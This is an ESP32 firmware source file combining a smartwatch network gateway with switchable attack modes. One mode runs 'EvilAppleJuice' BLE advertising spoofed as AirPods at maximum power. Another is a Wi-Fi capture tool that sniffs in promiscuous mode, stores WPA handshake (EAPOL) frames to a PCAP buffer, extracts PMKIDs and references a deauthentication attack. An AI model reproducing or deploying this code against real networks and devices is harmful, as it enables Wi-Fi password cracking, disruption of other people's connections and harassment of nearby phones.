    JsonDocument d;
    d["ok"] = true;
    d["flashSize"] = ESP.getFlashChipSize();
    d["freeHeap"] = ESP.getFreeHeap();
    d["flashMode"] = (int)ESP.getFlashChipMode();
    d["chipModel"] = ESP.getChipModel();
    d["chipCores"] = ESP.getChipCores();
    // OTA分区信息
    const esp_partition_t* running = esp_ota_get_running_partition();
    const esp_partition_t* next = esp_ota_get_next_update_partition(nullptr);
    if (running) {
      d["runningPartition"] = running->label;
      d["runningAddr"] = (uint32_t)running->address;
      d["runningSize"] = (uint32_t)running->size;
      esp_ota_img_states_t state = ESP_OTA_IMG_UNDEFINED;
      if (esp_ota_get_state_partition(running, &state) == ESP_OK) {
        d["partitionState"] = (int)state;
      }
    }
    if (next) {
      d["nextPartition"] = next->label;
      d["nextAddr"] = (uint32_t)next->address;
      d["nextSize"] = (uint32_t)next->size;
    }
    d["rollbackEnabled"] = true;
    sendJson(200, d);
  });
}

void maintainMdns() {
  if (WiFi.status() != WL_CONNECTED) {
    if (gMdnsStarted) { MDNS.end(); gMdnsStarted = false; }
    return;
  }
  if (!gMdnsStarted && MDNS.begin("hoshino-bridge")) {
    MDNS.addService("http", "tcp", 80);
    gMdnsStarted = true;
    Serial.println("MDNS_READY host=hoshino-bridge.local");
  }
}

// ---- 配网模式（首次配置 / BOOT 长按触发） ----

void setupTriggerPins() {
  pinMode(kSetupTriggerPin, INPUT_PULLUP);
}

bool setupTriggered() {
  // BOOT (GPIO0) is low only while pressed after normal application boot.
  return digitalRead(kSetupTriggerPin) == LOW;
}

void enterSetupMode() {
  gSetupMode = true;
  if (!gProject2Mode) {
    gWatchBridgeStopRequested = true;  // 停止任何进行中的桥接，让阻塞的 loop() 恢复
    gWatchAutoReconnectSuppressed = true;
  }
  WiFi.mode(WIFI_AP);
  const bool apStarted = WiFi.softAP(kApSsid, apPassword.c_str());
  if (!gServerStarted) {
    server.begin();
    gServerStarted = true;
  }
  Serial.printf("SETUP_MODE_ACTIVE ap=%s ip=%s started=%s\n",
                kApSsid, WiFi.softAPIP().toString().c_str(),
                apStarted ? "true" : "false");
}

// 独立任务检测 BOOT 长按：不依赖 loop()，因此即使 authenticateWatchSpp
// 同步阻塞了 Arduino 主循环，这个任务仍能触发配网。
static void setupTriggerTask(void*) {
  uint32_t since = 0;
  while (true) {
    if (setupTriggered()) {
      if (since == 0) since = millis();
      else if (millis() - since >= kSetupTriggerHoldMs) {
        // 10秒长按：强制切回项目1并进入配网模式
        Serial.println("SETUP_MODE_REASON boot_long_press_10s (force project1 + reboot)");
        prefs.putBool("force_setup", true);
        // 无论在哪个项目模式下，都强制切回项目1
        prefs.putInt("project", 1);
        prefs.putBool("project2", false);
        Serial.println("PROJECT_SWITCH_TO_1 via boot_long_press (all projects)");
        delay(300);  // 让 NVS 标志落盘
        ESP.restart();
      }
    } else {
      since = 0;
    }
    vTaskDelay(pdMS_TO_TICKS(100));
  }
}

void connectWifi() {
  WiFi.persistent(false);
  WiFi.setAutoReconnect(true);
  // When a home Wi-Fi is already configured, use STA-only mode so the
  // SoftAP netif does not consume the heap the Bluetooth controller needs.
  // The setup AP is only enabled when no Wi-Fi has been configured yet.
  if (ssid.isEmpty()) {
    WiFi.mode(WIFI_AP);
    const bool apStarted = WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("SoftAP started=%s ssid=%s ap=%s (no home wifi configured)\n",
                  apStarted ? "true" : "false", kApSsid, WiFi.softAPIP().toString().c_str());
    return;
  }
  // 认证/bootstrap 阶段可能已经非阻塞地启动过 STA（WiFi.mode+begin）。
  // 核心的 lowLevelInitDone 会守护 esp_wifi_init 不被重复调用，这里直接
  // 复用 Hoshino 原版的 mode()+begin() 即可。
  WiFi.mode(WIFI_STA);
  WiFi.begin(ssid.c_str(), wifiPass.c_str());
  uint32_t start=millis(); while(WiFi.status()!=WL_CONNECTED && millis()-start<60000){delay(250);}
  Serial.printf("STA mode connected=%s ip=%s\n",
                WiFi.status() == WL_CONNECTED ? "true" : "false",
                WiFi.localIP().toString().c_str());
  if (WiFi.status() == WL_CONNECTED) {
    gWatchInternetRouteReady = false;
    requestWatchInternetRouteRepair();
  }
  // mDNS is started lazily from loop() after the Bluetooth bridge has
  // initialised, to keep heap available for the Bluetooth controller.
}
}

void setup() {
  Serial.begin(2000000);
  // In the ESP-IDF+Arduino low-memory environment, true preserves the tiny
  // sdkconfig Wi-Fi buffer counts instead of Arduino's large dynamic default.
  // In the pure-Arduino fallback, use dynamic buffers to avoid reserving the
  // precompiled framework's much larger static TX pool up front.
#ifdef HOSHINO_LOW_MEMORY_SDKCONFIG
  WiFi.useStaticBuffers(true);
#else
  WiFi.useStaticBuffers(false);
#endif
  // Initialize the TCP/IP stack before any Bluetooth or network operations.
  // The tcpip thread is needed for tcpip_callback() used by the network bridge
  // (setupWatchNetworkProxy), which is called during Bluetooth auth, before
  // WiFi is connected. Without this, tcpip_callback asserts "Invalid mbox".
  tcpip_init(NULL, NULL);
#ifndef HOSHINO_DISABLE_LWIP_OVERRIDE
  hoshino_lwip_napt_override_marker();
#endif
  // Release the Bluetooth LE controller memory before Classic SPP init:
  // this firmware only uses Bluetooth Classic, and the BLE controller would
  // otherwise reserve ~32 KB of internal DRAM that the SPP host stack needs.
  // 注意：只在项目1模式下释放BLE内存；项目2需要BLE控制器！
  loadConfig();

  // 检查项目模式
  // 新版：使用 int "project" = 1/2/3
  // 旧版兼容：使用 bool "project2"
  gProjectMode = prefs.getInt("project", 0);
  if (gProjectMode == 0) {
    // 旧版迁移
    if (prefs.getBool("project2", false)) gProjectMode = 2;
    else gProjectMode = 1;
    prefs.putInt("project", gProjectMode);
  }
  gProject2Mode = (gProjectMode == 2);
  gProject3Mode = (gProjectMode == 3);
  gProject4Mode = (gProjectMode == 4);
  gProject5Mode = (gProjectMode == 5);
  gOtaMode = (gProjectMode == 6);
  Serial.printf("PROJECT_MODE=%d (1=watch, 2=ble, 3=wifi_capture, 4=mi_band_fetch(deprecated), 5=speedtest, 6=ota)\n", gProjectMode);

  // BOOT长按触发的强制配网：在任何项目模式下都优先处理
  if (prefs.getBool("force_setup", false)) {
    prefs.putBool("force_setup", false);
    prefs.putInt("project", 1);
    prefs.putBool("project2", false);
    gProjectMode = 1;
    gProject2Mode = false;
    gProject3Mode = false;
    gProject4Mode = false;
    gProject5Mode = false;
    gOtaMode = false;
    gForceSetupPending = true;
    Serial.println("FORCE_SETUP detected, entering setup mode (project reset to 1)");
  }

  // OTA回滚保护：标记当前固件为有效
  // 如果新固件启动成功到这里，说明固件正常，取消回滚
  // 如果新固件崩溃未能执行到这里，bootloader会自动回滚到上一个固件
  {
    const esp_partition_t* running = esp_ota_get_running_partition();
    if (running) {
      esp_ota_img_states_t state = ESP_OTA_IMG_UNDEFINED;
      if (esp_ota_get_state_partition(running, &state) == ESP_OK) {
        if (state == ESP_OTA_IMG_NEW || state == ESP_OTA_IMG_PENDING_VERIFY) {
          Serial.printf("OTA_FIRMWARE_MARK_VALID partition=%s state=%d\n", running->label, state);
          esp_ota_mark_app_valid_cancel_rollback();
        }
      }
    }
  }

  if (gProject4Mode) {
    // ====== 项目4：小米手环上网桥接 ======
    Serial.println("PROJECT4_MODE Mi Band Fetch Bridge starting");

    // 释放BLE内存，启用Classic-only BT模式（和项目一相同）
    esp_bt_controller_mem_release(ESP_BT_MODE_BLE);
    Serial.printf("P4_BT_MEM_RELEASED free=%lu\n", static_cast<unsigned long>(ESP.getFreeHeap()));

    // WiFi AP+STA 模式：AP开热点给手机连，STA连接家庭WiFi上网
    // 和项目一一样：persistent(false) 在 mode() 之前调用
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP_STA);
    WiFi.setAutoReconnect(true);
    WiFi.onEvent(p4WifiEventHandler);
    WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("PROJECT4_AP started ssid=%s ip=%s\n", kApSsid, WiFi.softAPIP().toString().c_str());

    // 从 NVS 加载已保存的 WiFi 和 BT 配置
    String savedSsid = prefs.getString("ssid", "");
    String savedPass = prefs.getString("wifi_pass", "");
    gP4BtAddr = prefs.getString("p4_bt_addr", "");
    gP4BtName = prefs.getString("p4_bt_name", "");
    gP4BtKey = prefs.getString("p4_bt_key", "");
    gP4ActivePackage = prefs.getString("p4_package", "");

    // 如果有保存的 WiFi，自动连接
    if (!savedSsid.isEmpty()) {
      Serial.printf("P4_WIFI_AUTO_CONNECT ssid=%s\n", savedSsid.c_str());
      gP4WifiSsid = savedSsid;
      gP4WifiConnecting = true;
      gP4WifiConnectStartMs = millis();
      WiFi.begin(savedSsid.c_str(), savedPass.c_str());
    }

    // 如果有保存的 BT 地址，自动连接手环
    if (gP4BtAddr.length() == 17) {
      Serial.printf("P4_BT_AUTO_CONNECT addr=%s\n", gP4BtAddr.c_str());
      // 异步连接，不阻塞 setup，在 p4Loop 中自动重连
      gP4BtConnecting = true;
      gP4BtReconnectAttempts = 0;
    }

    // 初始化 LED
    pinMode(kHeartbeatLedPin, OUTPUT);

    // 启动 HTTP 服务器
    setupRoutes();
    server.begin();
    gServerStarted = true;

    // BOOT 长按检测
    setupTriggerPins();
    xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);

    Serial.println("PROJECT4_READY ap=on sta=ready bt=classic_spp (DEPRECATED)");
    return;  // 不执行项目1的setup
  }

  if (gOtaMode) {
    // ====== 空中升级模式 ======
    Serial.println("OTA_MODE starting");

    // 释放BT内存（OTA不需要蓝牙）
    esp_bt_controller_mem_release(ESP_BT_MODE_BTDM);
    Serial.printf("OTA_BT_MEM_RELEASED free=%lu\n", static_cast<unsigned long>(ESP.getFreeHeap()));

    // WiFi AP模式（仅热点，不需要STA）
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP);
    WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("OTA_AP started ssid=%s ip=%s\n", kApSsid, WiFi.softAPIP().toString().c_str());

    // 初始化LED
    pinMode(kHeartbeatLedPin, OUTPUT);

    // 启动HTTP服务器
    setupRoutes();
    server.begin();
    gServerStarted = true;

    // BOOT键检测
    setupTriggerPins();
    xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);

    Serial.println("OTA_READY ap=on");
    return;
  }

  if (gProject5Mode) {
    // ====== 项目5：网络测速 ======
    Serial.println("PROJECT5_MODE Network Speed Test starting");

    // 释放BT内存（测速不需要蓝牙）
    esp_bt_controller_mem_release(ESP_BT_MODE_BTDM);
    Serial.printf("P5_BT_MEM_RELEASED free=%lu\n", static_cast<unsigned long>(ESP.getFreeHeap()));

    // WiFi AP+STA 模式
    WiFi.persistent(false);
    WiFi.mode(WIFI_AP_STA);
    WiFi.setAutoReconnect(true);
    WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("PROJECT5_AP started ssid=%s ip=%s\n", kApSsid, WiFi.softAPIP().toString().c_str());

    // 从NVS加载已保存的WiFi
    String savedSsid = prefs.getString("p5_ssid", "");
    String savedPass = prefs.getString("p5_pass", "");
    if (!savedSsid.isEmpty()) {
      Serial.printf("P5_WIFI_AUTO_CONNECT ssid=%s\n", savedSsid.c_str());
      WiFi.begin(savedSsid.c_str(), savedPass.c_str());
    }

    // 初始化LED
    pinMode(kHeartbeatLedPin, OUTPUT);

    // 启动HTTP服务器
    setupRoutes();
    server.begin();
    gServerStarted = true;

    // BOOT键检测
    setupTriggerPins();
    xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);

    Serial.println("PROJECT5_READY ap=on sta=ready");
    return;
  }

  if (gProject3Mode) {
    // ====== 项目3：WiFi握手包抓取 ======
    Serial.println("PROJECT3_MODE WiFi Capture Tool starting");
    
    // 释放BLE内存（项目3不需要蓝牙）
    esp_bt_controller_mem_release(ESP_BT_MODE_BTDM);
    Serial.printf("PROJECT3_BT_MEM_RELEASED free=%lu\n", static_cast<unsigned long>(ESP.getFreeHeap()));
    
    // WiFi AP+STA 模式：AP开热点给手机连，STA扫描/连接目标WiFi
    WiFi.mode(WIFI_AP_STA);
    // 注册WiFi事件处理器，跟踪STA连接状态
    WiFi.onEvent(wifiEventHandler);
    WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("PROJECT3_AP started ssid=%s ip=%s\n", kApSsid, WiFi.softAPIP().toString().c_str());
    
    // 初始化LED
    pinMode(kHeartbeatLedPin, OUTPUT);
    
    // 分配PCAP缓冲区
    if (!gPcapBuffer) {
      gPcapBuffer = (uint8_t*)malloc(PCAP_MAX_SIZE);
      if (gPcapBuffer) {
        // 写入PCAP全局头
        PcapGlobalHeader hdr;
        memcpy(gPcapBuffer, &hdr, sizeof(hdr));
        gPcapSize = sizeof(hdr);
        Serial.printf("PROJECT3_PCAP buffer allocated %d bytes\n", PCAP_MAX_SIZE);
      } else {
        Serial.println("PROJECT3_PCAP alloc FAILED");
      }
    }
    
    // 启动HTTP服务器
    setupRoutes();
    server.begin();
    gServerStarted = true;
    
    // BOOT键检测（15秒重置到项目1）
    setupTriggerPins();
    xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);
    
    Serial.println("PROJECT3_READY ap=on sta=ready pcap=initialized");
    return;  // 不执行项目1的setup
  }

  if (gProject2Mode) {
    // ====== 项目2：EvilAppleJuice BLE 广播 ======
    // 手动初始化BT控制器（BTDM双模），确保BLE真正启动
    Serial.println("PROJECT2_MODE init BT controller (BTDM mode)");
    esp_bt_controller_config_t bt_cfg = BT_CONTROLLER_INIT_CONFIG_DEFAULT();
    esp_err_t bt_err = esp_bt_controller_init(&bt_cfg);
    Serial.printf("PROJECT2_BT ctrl_init=%s\n", esp_err_to_name(bt_err));
    bt_err = esp_bt_controller_enable(ESP_BT_MODE_BTDM);
    Serial.printf("PROJECT2_BT ctrl_enable=%s\n", esp_err_to_name(bt_err));
    delay(100);

    // 设置BLE最大功率（DEFAULT类型覆盖所有场景）
    esp_power_level_t powerLevel = ESP_PWR_LVL_P9;
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_DEFAULT, powerLevel);
    esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, powerLevel);

    Serial.println("PROJECT2_MODE starting EvilAppleJuice BLE advertising");
    BLEDevice::init("AirPods 69");
    delay(200);  // 给BLE协议栈充分初始化时间

    BLEServer *pServer = BLEDevice::createServer();
    pAdvertising = pServer->getAdvertising();

    // 不设置 setMinInterval/setMaxInterval（原版代码注释掉了）
    // 由ESP-IDF使用默认广播间隔，避免手动设置导致BLE栈异常

    // 设置随机设备地址
    esp_bd_addr_t null_addr = {0xFE, 0xED, 0xC0, 0xFF, 0xEE, 0x69};
    pAdvertising->setDeviceAddress(null_addr, BLE_ADDR_TYPE_RANDOM);
    gProject2BleReady = true;
    Serial.printf("PROJECT2_BLE_INIT_DONE free_heap=%lu\n", static_cast<unsigned long>(ESP.getFreeHeap()));

    // 强制开启WiFi热点
    WiFi.mode(WIFI_AP);
    WiFi.softAP(kApSsid, apPassword.c_str());
    Serial.printf("PROJECT2_AP started ssid=%s ip=%s\n", kApSsid, WiFi.softAPIP().toString().c_str());

    // 初始化LED
    pinMode(kHeartbeatLedPin, OUTPUT);

    // 启动HTTP服务器（显示项目2页面）
    setupRoutes();
    server.begin();
    gServerStarted = true;

    // 启动BOOT长按检测任务（项目2也能长按BOOT切回项目1）
    setupTriggerPins();
    xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);

    Serial.println("PROJECT2_READY ble=advertising ap=on");
    return;  // 不执行项目1的setup
  }

  // ====== 项目1：手表网关 ======
  // 只在项目1下释放BLE内存（项目2需要BLE）
  esp_bt_controller_mem_release(ESP_BT_MODE_BLE);
  Serial.printf("HOSHINO_BLE_MEM_RELEASED free=%lu largest=%lu\n",
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(ESP.getMaxAllocHeap()));
  setupTriggerPins();
  // 板载心跳 LED（D2/GPIO2）
  pinMode(kHeartbeatLedPin, OUTPUT);
  digitalWrite(kHeartbeatLedPin, LOW);
  // OLED/Wire also consume and fragment heap. If this is a configured normal
  // boot, defer their initialization until STA has obtained an IP; Bluetooth
  // auth + Wi-Fi init get the cleanest possible WROOM heap. In first-setup AP
  // mode we can initialize the display immediately because no Classic-BT bridge
  // is competing for RAM.
  const bool displayCanStartEarly = ssid.isEmpty() ||
                                    watchMac.length() != 17 ||
                                    watchAuthKey.length() != 32;
  if (displayCanStartEarly) {
    initDisplay();
  } else {
    gDisplayInitDeferred = true;
    Serial.println("DISPLAY_INIT_DEFERRED until=wifi_got_ip");
  }
  // 独立任务检测 GPIO 短接（不依赖被桥接阻塞的 loop()）。
  xTaskCreatePinnedToCore(setupTriggerTask, "hoshino_setup_trig", 2048, nullptr, 1, nullptr, 1);
  if (!gBridgeStateMutex) gBridgeStateMutex = xSemaphoreCreateMutex();
  // ASR result queue is optional; scheduleWatchAsrJob() allocates it lazily.
  gWatchStreamCaptureFsReady = false;  // mounted lazily on first capture
  Serial.printf("WATCH_CAPTURE_FS lazy_mount=%s\n", gWatchStreamCaptureFsReady ? "true" : "false");
  // Wi-Fi is NOT connected here: it is brought up inside watchBridgeTaskMain
  // AFTER Bluetooth auth succeeds, to keep heap large/unfragmented for BT init.
  setupRoutes();
  Serial.println("WATCH_RETURN_PATH_TRACER v7 enabled");
  Serial.println("HOSHINO_MEM_OPT v7 shared_spp_frame=true reused_tx_scratch=true lazy_asr_queue=true");
  Serial.printf("Hoshino Bridge ready. watch_configured=%s\n",
                (watchMac.length()==17 && watchAuthKey.length()==32) ? "true" : "false");

  // BOOT 长按触发的强制配网：重启后检测到标志，直接进入 SoftAP 配网模式。
  if (gForceSetupPending || prefs.getBool("force_setup", false)) {
    gForceSetupPending = false;
    prefs.putBool("force_setup", false);  // 清除一次性标志
    // 同时清除项目2标志，确保回到项目1
    if (gProject2Mode) {
      prefs.putBool("project2", false);
      gProject2Mode = false;
      Serial.println("PROJECT_CLEAR via force_setup");
    }
    Serial.println("SETUP_MODE_REASON io_short_reboot");
    enterSetupMode();
    return;
  }

  // 首次配网：完全没有 Wi-Fi 配置（或缺少手表 key）时，直接进入 SoftAP 配网模式。
  const bool needSetup = ssid.isEmpty() || watchMac.length() != 17 || watchAuthKey.length() != 32;
  if (needSetup) {
    // 如果项目2标志为true但没有任何配置，说明是残留状态，清除它
    if (gProject2Mode) {
      prefs.putBool("project2", false);
      gProject2Mode = false;
      Serial.println("PROJECT_CLEAR via first_boot_no_config");
    }
    Serial.println("SETUP_MODE_REASON first_boot_no_config");
    enterSetupMode();
    return;  // 配网模式下不启动桥接，等用户在网页上保存配置后重启。
  }

  // 只要 Watch MAC + Auth Key 完整，就自动启动桥接
  // 设置自动重连为true（原来依赖autoConnectWatch标志，现在强制开启）
  autoConnectWatch = true;
  if (watchMac.length() == 17 && watchAuthKey.length() == 32) {
    String error;
    if (!startWatchBridge(error)) Serial.printf("WATCH_AUTOSTART_FAILED reason=%s\n", error.c_str());
  }
  // HTTP server is started from loop() once home Wi-Fi is connected
  // (lwIP must be initialised first).
}

// ==================== 项目3：WiFi握手包抓取 ====================

// 向PCAP缓冲区追加一个抓到的帧
void IRAM_ATTR pcapAppendFrame(const uint8_t *data, size_t len) {
  if (!gPcapBuffer || !gCaptureRunning) return;
  if (gPcapSize + sizeof(PcapRecordHeader) + len > PCAP_MAX_SIZE) {
    Serial.println("PCAP buffer full, stopping capture");
    captureLog("PCAP缓冲区已满 (%d bytes)，停止捕获", PCAP_MAX_SIZE);
    gCaptureRunning = false;
    gCaptureFinished = true;
    return;
  }
  
  // 写入PCAP记录头
  PcapRecordHeader rh;
  uint32_t now = millis();
  rh.ts_sec = now / 1000;
  rh.ts_usec = (now % 1000) * 1000;
  rh.incl_len = len;
  rh.orig_len = len;
  memcpy(gPcapBuffer + gPcapSize, &rh, sizeof(rh));
  gPcapSize += sizeof(rh);
  
  // 写入帧数据
  memcpy(gPcapBuffer + gPcapSize, data, len);
  gPcapSize += len;
  gCaptureFrameCount++;
}

// WiFi Promiscuous模式回调：抓取所有帧并记录详细协议信息
void IRAM_ATTR wifiPromiscuousCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!gCaptureRunning || !buf) return;
  
  wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
  uint8_t *payload = pkt->payload;
  size_t len = pkt->rx_ctrl.sig_len;
  int8_t rssi = pkt->rx_ctrl.rssi;
  uint8_t channel = pkt->rx_ctrl.channel;
  
  // 限制单帧大小
  if (len > 2048) len = 2048;
  if (len < 10) return;
  
  // 解析帧信息
  uint8_t frameCtrl0 = payload[0];
  uint8_t frameType = (frameCtrl0 >> 2) & 0x03;
  uint8_t subtype = (frameCtrl0 >> 4) & 0x0F;
  
  // 1. 记录所有帧到数据包日志（Wireshark风格）
  PacketEntry pe;
  memset(&pe, 0, sizeof(pe));
  parseWifiFrame(payload, len, rssi, channel, pe);
  packetLogAdd(pe);
  
  // 2. 判断是否需要存入PCAP文件
  bool saveToPcap = false;
  
  if (frameType == 2) { // 数据帧
    // 检查是否包含LLC/SNAP头部
    uint8_t macHdrLen = 24;
    if (subtype & 0x08) macHdrLen = 26; // QoS Data
    
    if (len >= macHdrLen + 8) {
      uint8_t *llc = payload + macHdrLen;
      if (llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03) {
        uint16_t etherType = (llc[6] << 8) | llc[7];
        if (etherType == 0x888E) {
          // EAPOL帧！存入PCAP
          saveToPcap = true;
          captureLog("EAPOL握手帧捕获! %s→%s len=%d (关键帧!)", 
                     macToStr(pe.srcMac).c_str(), macToStr(pe.dstMac).c_str(), (int)len);
          // 尝试提取PMKID
          if (!gPmkidFound) {
            extractPmkidFromEapol(payload, len, frameType, subtype);
          }
        }
      }
    }
  } else if (frameType == 0) { // 管理帧
    // Auth和Assoc帧存入PCAP
    if (subtype == 11 || subtype == 0 || subtype == 1) {
      saveToPcap = true;
      captureLog("管理帧 %s %s→%s len=%d", 
                 pe.protocol,
                 macToStr(pe.srcMac).c_str(), macToStr(pe.dstMac).c_str(), (int)len);
    }
  }
  
  if (saveToPcap) {
    pcapAppendFrame(payload, len);
  }
}

// 重置PCAP缓冲区
void pcapReset() {
  if (gPcapBuffer) {
    PcapGlobalHeader hdr;
    memcpy(gPcapBuffer, &hdr, sizeof(hdr));
    gPcapSize = sizeof(hdr);
  }
  gCaptureFrameCount = 0;
}

// WiFi事件回调：跟踪连接状态
void wifiEventHandler(WiFiEvent_t event) {
  switch (event) {
    case ARDUINO_EVENT_WIFI_STA_CONNECTED:
      gWifiConnected = true;
      gConnectInProgress = false;
      gConnectError = "";
      Serial.printf("WIFI_STA_CONNECTED ssid=%s\n", gConnectedSsid.c_str());
      captureLog("WiFi已连接到 %s", gConnectedSsid.c_str());
      break;
    case ARDUINO_EVENT_WIFI_STA_DISCONNECTED:
      gWifiConnected = false;
      if (gConnectInProgress) {
        gConnectError = "认证失败或AP不可达";
        gConnectInProgress = false;
        Serial.println("WIFI_STA_DISCONNECTED during connect attempt");
        captureLog("WiFi连接断开 - 认证失败或AP不可达（这会触发EAPOL握手）");
      }
      break;
    case ARDUINO_EVENT_WIFI_STA_GOT_IP:
      gWifiConnected = true;
      gConnectInProgress = false;
      Serial.printf("WIFI_STA_GOT_IP ip=%s\n", WiFi.localIP().toString().c_str());
      captureLog("获取IP地址: %s", WiFi.localIP().toString().c_str());
      break;
    default:
      break;
  }
}

// 开始握手包抓取：使用真实密码连接目标AP，在连接过程中捕获EAPOL握手包
void startCapture(const String& targetSsid, const uint8_t* targetBssid, int channel, const String& password) {
  gTargetSsid = targetSsid;
  memcpy(gTargetBssid, targetBssid, 6);
  gCaptureChannel = channel;
  gConnectedSsid = targetSsid;
  
  // 清空日志和数据包列表
  clearCaptureLog();
  clearPacketLog();
  gPmkidFound = false;
  gDeauthRunning = false;
  gDeauthSentCount = 0;
  
  // 重置PCAP
  pcapReset();
  gCaptureFinished = false;
  gCaptureRunning = true;
  gCaptureStartMs = millis();
  gCaptureFrameCount = 0;
  gWifiConnected = false;
  gConnectInProgress = true;
  gConnectError = "";
  gConnectStartMs = millis();
  
  captureLog("开始抓包: SSID=%s 信道=%d 密码长度=%d", targetSsid.c_str(), channel, password.length());
  
  Serial.printf("CAPTURE_START ssid=%s channel=%d pwd_len=%d\n", targetSsid.c_str(), channel, password.length());
  
  // 先断开STA（如果已连接）
  WiFi.disconnect(false, true);
  delay(200);
  captureLog("STA已断开，准备切换信道");
  
  // 确保AP+STA模式
  WiFi.mode(WIFI_AP_STA);
  delay(50);
  
  // 设置STA到目标信道（必须在promiscuous模式之前设置）
  esp_wifi_set_channel((uint8_t)channel, WIFI_SECOND_CHAN_NONE);
  delay(50);
  captureLog("已切换到信道 %d", channel);
  
  // 启用Promiscuous模式：捕获所有帧类型以确保不遗漏EAPOL
  wifi_promiscuous_filter_t filter;
  filter.filter_mask = WIFI_PROMIS_FILTER_MASK_ALL;
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(wifiPromiscuousCb);
  esp_wifi_set_promiscuous(true);
  
  captureLog("Promiscuous模式已启用 (ALL filter)，开始监听");
  Serial.println("CAPTURE_PROMISCUOUS_MODE enabled (ALL filter)");
  
  // 使用用户提供的密码连接目标AP
  // 连接过程中会触发4次握手（EAPOL Key exchange），promiscuous模式会捕获这些帧
  // 即使密码错误，AP也会发送M1，客户端会回复M2（MIC错误），AP会拒绝
  // 如果密码正确，完整的4次握手都会被捕获
  WiFi.begin(targetSsid.c_str(), password.c_str(), channel, targetBssid, false);
  captureLog("正在用%s密码连接 %s ...", password.length()>0?"真实":"空", targetSsid.c_str());
  Serial.println("CAPTURE_STA_connecting (real password, capturing handshake)");
}

// 停止抓取
void stopCapture() {
  gCaptureRunning = false;
  gCaptureFinished = true;
  gConnectInProgress = false;
  
  // 停止Deauth攻击
  stopDeauth();
  
  captureLog("停止抓包: 共 %d EAPOL帧, PCAP %d bytes", gCaptureFrameCount, (int)gPcapSize);
  
  // 关闭Promiscuous模式
  esp_wifi_set_promiscuous(false);
  captureLog("Promiscuous模式已关闭");
  
  // 断开STA
  WiFi.disconnect(false, true);
  gWifiConnected = false;
  captureLog("STA已断开");
  
  Serial.printf("CAPTURE_STOP frames=%d pcap_size=%d wifi_connected=%d\n", gCaptureFrameCount, (int)gPcapSize, gWifiConnected);
}

// 项目3的WiFi扫描（STA模式扫描，AP保持运行）
String scanWifiP3() {
  Serial.println("PROJECT3_WIFI_SCAN starting");
  gWifiScanInProgress = true;
  
  // STA扫描，不阻塞AP
  int n = WiFi.scanNetworks(false, false, false, 300);
  
  JsonDocument d;
  d["ready"] = true;
  JsonArray networks = d["networks"].to<JsonArray>();
  
  for (int i = 0; i < n; i++) {
    JsonObject net = networks.add<JsonObject>();
    net["ssid"] = WiFi.SSID(i);
    net["bssid"] = WiFi.BSSIDstr(i);
    net["rssi"] = WiFi.RSSI(i);
    net["channel"] = WiFi.channel(i);
    net["secure"] = WiFi.encryptionType(i) != WIFI_AUTH_OPEN;
    net["encryption"] = (int)WiFi.encryptionType(i);
  }
  
  WiFi.scanDelete();
  gWifiScanInProgress = false;
  
  String result;
  serializeJson(d, result);
  Serial.printf("PROJECT3_WIFI_SCAN done found=%d\n", n);
  return result;
}

// 项目3的Web页面HTML
const char kProject3WebUi[] PROGMEM = R"HTML3(
<!doctype html><html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>WiFi Capture Tool</title>
<style>
*{box-sizing:border-box}
body{font-family:system-ui,-apple-system,sans-serif;background:#0a0e14;color:#e0e8f0;max-width:900px;margin:0 auto;padding:12px}
.card{background:#131820;border:1px solid #2a3441;border-radius:12px;padding:14px;margin:10px 0}
h2{margin:0 0 4px;font-size:1.3em}
h3{margin:0 0 8px;font-size:1.05em;color:#8ab4f8}
h4{margin:10px 0 4px;font-size:.95em;color:#58a5ff}
button{width:100%;padding:12px;margin:4px 0;border-radius:10px;border:1px solid #3a4734;background:#1a7a4c;color:#fff;cursor:pointer;font-size:14px;font-weight:600;transition:all .15s}
button:active{transform:scale(.97)}
button:disabled{opacity:.45;cursor:not-allowed}
.btn-danger{background:#c0392b;border-color:#922b21}
.btn-blue{background:#2980b9;border-color:#1f6391}
.btn-warn{background:#e67e22;border-color:#c0651a}
.btn-purple{background:#8e44ad;border-color:#6c3483}
.muted{opacity:.65;font-size:.85em;line-height:1.5}
input,select{width:100%;padding:11px;margin:4px 0;border-radius:8px;border:1px solid #3a4734;background:#0d1117;color:#e0e8f0;font-size:14px}
input:focus,select:focus{border-color:#2980b9;outline:none}
label{display:block;font-size:.85em;opacity:.8;margin:6px 0 2px}
table{width:100%;border-collapse:collapse;font-size:12px}
th,td{padding:4px 6px;text-align:left;border-bottom:1px solid #2a3441;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
th{color:#8ab4f8;font-weight:600;font-size:.75em;text-transform:uppercase;position:sticky;top:0;background:#131820;z-index:1}
.ap-row{cursor:pointer;transition:background .1s}
.ap-row:hover{background:#1a2330}
.ap-row.selected{background:#1e3a5f}
.progress{width:100%;height:6px;background:#2a3441;border-radius:3px;margin:6px 0;overflow:hidden}
.progress-bar{height:100%;background:linear-gradient(90deg,#1a7a4c,#2ecc71);border-radius:3px;transition:width .3s}
.badge{display:inline-block;padding:2px 8px;border-radius:10px;font-size:.7em;font-weight:700}
.badge-running{background:#e67e22;color:#fff;animation:pulse 1.5s infinite}
.badge-done{background:#1a7a4c;color:#fff}
